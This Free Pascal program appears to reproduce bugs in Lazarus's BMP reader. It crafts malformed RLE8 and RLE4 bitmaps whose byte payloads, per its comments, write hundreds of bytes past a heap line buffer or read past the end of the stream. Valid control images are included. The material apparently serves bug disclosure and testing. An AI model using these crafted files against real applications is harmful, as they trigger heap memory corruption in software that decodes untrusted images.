program repro_bmp_rle;
{$mode objfpc}{$H+}
uses
  Classes, SysUtils, IntfGraphics, FPImage;

procedure PutU16(var B: TBytes; Off: Integer; V: Word);
begin
  B[Off] := V and $FF;
  B[Off + 1] := (V shr 8) and $FF;
end;

procedure PutU32(var B: TBytes; Off: Integer; V: LongWord);
begin
  B[Off] := V and $FF;
  B[Off + 1] := (V shr 8) and $FF;
  B[Off + 2] := (V shr 16) and $FF;
  B[Off + 3] := (V shr 24) and $FF;
end;

function MakeRleBmp(Width, Height: LongWord; BitCount: Word; Compression: LongWord;
  const Payload: array of Byte): TBytes;
var
  HeadSize, PalSize, Total, I: Integer;
begin
  Result := nil;
  HeadSize := 14 + 40;
  PalSize := 8; // 2 palette entries (0=black, 1=red)
  Total := HeadSize + PalSize + Length(Payload);
  SetLength(Result, Total);
  FillChar(Result[0], Total, 0);
  // BITMAPFILEHEADER
  Result[0] := Ord('B');
  Result[1] := Ord('M');
  PutU32(Result, 2, Total);
  PutU32(Result, 10, HeadSize + PalSize);
  // BITMAPINFOHEADER
  PutU32(Result, 14, 40);
  PutU32(Result, 18, Width);
  PutU32(Result, 22, Height);
  PutU16(Result, 26, 1);
  PutU16(Result, 28, BitCount);
  PutU32(Result, 30, Compression); // 1=BI_RLE8, 2=BI_RLE4
  PutU32(Result, 34, Length(Payload));
  PutU32(Result, 46, 2); // biClrUsed = 2
  // Palette entry 1 = red (B=0, G=0, R=255, A=0)
  Result[HeadSize + 6] := 255;
  for I := 0 to High(Payload) do
    Result[HeadSize + PalSize + I] := Payload[I];
end;

var
  Mode: string;
  Data: TBytes;
  MS: TMemoryStream;
  Img: TLazIntfImage;
  Reader: TLazReaderBMP;
begin
  Mode := ParamStr(1);
  if Mode = 'rle8_oob_terminated' then
    // 2x1 8bpp BI_RLE8 (FReadSize=4, FLineBuf=7B); writes 255x 0x41 total (248B past buffer)
    Data := MakeRleBmp(2, 1, 8, 1, [$FF, $41, $00, $01])
  else if Mode = 'rle8_oob_unterm' then
    // No EOL/EOB; unchecked Stream.Read keeps repeating [$FF, $41] across heap
    Data := MakeRleBmp(2, 1, 8, 1, [$FF, $41])
  else if Mode = 'rle4_oob_terminated' then
    // 2x1 4bpp BI_RLE4 (FReadSize=4, FLineBuf=7B); writes 128x 0x41 total (121B past buffer)
    Data := MakeRleBmp(2, 1, 4, 2, [$FF, $41, $00, $01])
  else if Mode = 'rle4_oob_unterm' then
    Data := MakeRleBmp(2, 1, 4, 2, [$FF, $41])
  else if Mode = 'rle8_abs_eof' then
    // Absolute mode count=255 with only 2 bytes left; unchecked Read + no EOF break
    Data := MakeRleBmp(2, 1, 8, 1, [$00, $FF, $41, $42])
  else if Mode = 'rle4_abs_eof' then
    Data := MakeRleBmp(2, 1, 4, 2, [$00, $FF, $41, $42])
  else if Mode = 'rle8_abs_eof_short' then
    // Count=4 fits in ReadSize=4, but stream only has 2 bytes left
    Data := MakeRleBmp(4, 1, 8, 1, [$00, $04, $01, $02])
  else if Mode = 'rle4_abs_eof_short' then
    // 6 nibbles (3 bytes) fits in ReadSize=4, but stream only has 1 byte left
    Data := MakeRleBmp(8, 1, 4, 2, [$00, $06, $12])
  else if Mode = 'rle4_odd_abs_oob' then
    // Odd nibble continuation (3 nibbles) + 15 literal nibbles on 4-byte scanline (7B FLineBuf)
    Data := MakeRleBmp(2, 1, 4, 2, [$03, $10, $00, $0F, $11, $11, $11, $11, $11, $11, $11, $11, $00, $01])
  else if Mode = 'valid_rle8' then
    // 4x2 bottom-up valid BI_RLE8: stream row 0 (y=1) encoded(4x1)+EOL,
    //   stream row 1 (y=0) literal(3: 1,0,1 + pad)+encoded(1x0)+EOB
    Data := MakeRleBmp(4, 2, 8, 1, [$04, $01, $00, $00, $00, $03, $01, $00, $01, $00, $01, $00, $00, $01])
  else if Mode = 'valid_rle4' then
    // 4x2 bottom-up valid BI_RLE4: stream row 0 (y=1) odd encoded(3: 1,0,1)+encoded(1: 0)+EOL,
    //   stream row 1 (y=0) odd encoded(1: 1)+odd literal(3: 0,1,0)+EOB
    Data := MakeRleBmp(4, 2, 4, 2, [$03, $10, $01, $00, $00, $00, $01, $10, $00, $03, $01, $00, $00, $01])
  else
  begin
    WriteLn('Usage: repro_bmp_rle <mode>');
    Halt(2);
  end;

  WriteLn(Mode, ': BMP size=', Length(Data), ' bytes');
  MS := TMemoryStream.Create;
  Img := TLazIntfImage.Create(0, 0);
  Reader := TLazReaderBMP.Create;
  Reader.UpdateDescription := True;
  try
    MS.WriteBuffer(Data[0], Length(Data));
    MS.Position := 0;
    try
      Img.LoadFromStream(MS, Reader);
      WriteLn(Mode, ': LOADED ', Img.Width, 'x', Img.Height);
      if Mode = 'valid_rle8' then
        WriteLn(Mode, ': PIXELS r0c0=', Img.Colors[0, 0].Red, ' r0c1=', Img.Colors[1, 0].Red, ' r0c2=', Img.Colors[2, 0].Red, ' r0c3=', Img.Colors[3, 0].Red,
                ' r1c0=', Img.Colors[0, 1].Red, ' r1c1=', Img.Colors[1, 1].Red, ' r1c2=', Img.Colors[2, 1].Red, ' r1c3=', Img.Colors[3, 1].Red)
      else if Mode = 'valid_rle4' then
        WriteLn(Mode, ': PIXELS r0c0=', Img.Colors[0, 0].Red, ' r0c1=', Img.Colors[1, 0].Red, ' r0c2=', Img.Colors[2, 0].Red, ' r0c3=', Img.Colors[3, 0].Red,
                ' r1c0=', Img.Colors[0, 1].Red, ' r1c1=', Img.Colors[1, 1].Red, ' r1c2=', Img.Colors[2, 1].Red, ' r1c3=', Img.Colors[3, 1].Red);
    except
      on E: Exception do
        WriteLn(Mode, ': EXCEPTION ', E.ClassName, ': ', E.Message);
    end;
  finally
    Reader.Free;
    Img.Free;
    MS.Free;
  end;
end.
